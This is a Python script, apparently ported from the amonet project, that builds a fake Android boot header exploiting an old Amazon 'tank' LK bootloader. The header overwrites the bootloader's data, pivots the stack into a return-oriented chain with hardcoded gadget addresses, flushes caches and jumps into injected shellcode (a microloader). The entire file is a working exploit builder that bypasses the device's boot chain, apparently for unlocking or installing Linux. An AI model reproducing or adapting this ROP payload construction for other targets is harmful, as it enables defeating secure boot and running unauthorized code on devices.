#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
# Copyright (C) 2019 Ilya Zhuravlev (amonet microloader/inject_microloader.py); the
# tank addresses from amonet's tank branch. Ported into Orchard 2026-12-23
# (LICENSES/amonet.txt). Orchard: makes only the 1 KiB fake header; the install
# (OrchardLinux/tools) puts it in front of an image, the image's own header at +0x400.
"""The fake boot header for Amazon's old tank LK: microloader.bin behind a return chain.

    inject.py MICROLOADER.BIN OUT

Amazon's old LK copies a boot header's "kernel" (kernel_size bytes from the
partition at page_size) to kernel_addr whatever that is. This header says 0x1000
bytes at page 0x40 go to 0x81e67ff0: the header itself lands over LK's data at
0x81e68000, and LK's next indirect call goes into the chain below, which cleans
the caches and enters the microloader at 0x81e68100 (+0x150 in the header).
Every address is of that LK build (amonet).
"""
import struct
import sys

BASE = 0x81E00000
# baa4: pop {r0, r1, r2, r3, r4, r6, r7, r8, ip, lr, pc}
POP_R0_R1_R2_R3_R4_R6_R7_R8_IP_LR_PC = BASE + 0xBAA4
# 3aba4: pop {pc}
POP_PC = BASE + 0x3ABA4
# 1d98: blx r3; pop {r3, pc}
BLX_R3_POP_R3 = BASE + 0x1D98 | 1
CACHE_FUNC = BASE + 0x3AB94
INJECT_ADDR = BASE + 0x68000
INJECT_SIZE = 0x1000
SHELLCODE_ADDR = INJECT_ADDR + 0x100
SHELLCODE_SIZE = 0x200
# 3fbd4: ldmdbmi r3, {r0, r2, r3, r4, r7, r8, r9, sl, sp, lr, pc}
PIVOT = BASE + 0x3FBD4
HEADER = 0x400


def header(shellcode):
    """The 1 KiB fake header with SHELLCODE (the microloader) at +0x150."""
    if len(shellcode) > SHELLCODE_SIZE:
        raise ValueError(f'the microloader is {len(shellcode)} bytes, at most {SHELLCODE_SIZE} fit')
    hdr = bytes.fromhex('414E44524F494421')  # ANDROID!
    hdr += struct.pack('<II', INJECT_SIZE, INJECT_ADDR - 0x10)
    hdr += bytes.fromhex('0000000000000044000000000000F0400000004840000000000000002311040E'
                         '00000000000000000000000000000000')
    # So that TZ still starts while LK takes the kernel for a 32-bit one (amonet).
    hdr += b'bootopt=64S3,32N2,32N2'
    hdr += b'\x00' * 0xE
    hdr += struct.pack('<II', INJECT_ADDR + 0x4C, PIVOT)  # r3, pc
    hdr += b'\x00' * 0x24
    hdr += struct.pack('<III', INJECT_ADDR + 0x5C, 0, POP_PC)  # sp, lr, pc
    hdr += b'\x00' * 0x10
    # Clean the data cache, flush the instruction cache, enter the microloader.
    chain = [POP_R0_R1_R2_R3_R4_R6_R7_R8_IP_LR_PC,
             SHELLCODE_ADDR, SHELLCODE_SIZE, 0xDEAD, CACHE_FUNC, 0xDEAD, 0xDEAD, 0xDEAD, 0xDEAD, 0xDEAD, 0xDEAD,
             BLX_R3_POP_R3,
             0xDEAD, SHELLCODE_ADDR]
    hdr += b''.join(struct.pack('<I', word) for word in chain)
    want = SHELLCODE_ADDR - INJECT_ADDR + 0x40 + 0x10
    if len(hdr) > want:
        raise ValueError('the return chain runs into the microloader')
    hdr += b'\x00' * (want - len(hdr))
    hdr += shellcode
    if len(hdr) > HEADER:
        raise ValueError('the fake header is longer than 1 KiB')
    return hdr + b'\x00' * (HEADER - len(hdr))


def main(argv):
    if len(argv) != 3:
        raise SystemExit('usage: inject.py MICROLOADER.BIN OUT')
    with open(argv[1], 'rb') as source:
        code = source.read()
    with open(argv[2], 'xb') as output:
        output.write(header(code))


if __name__ == '__main__':
    main(sys.argv)
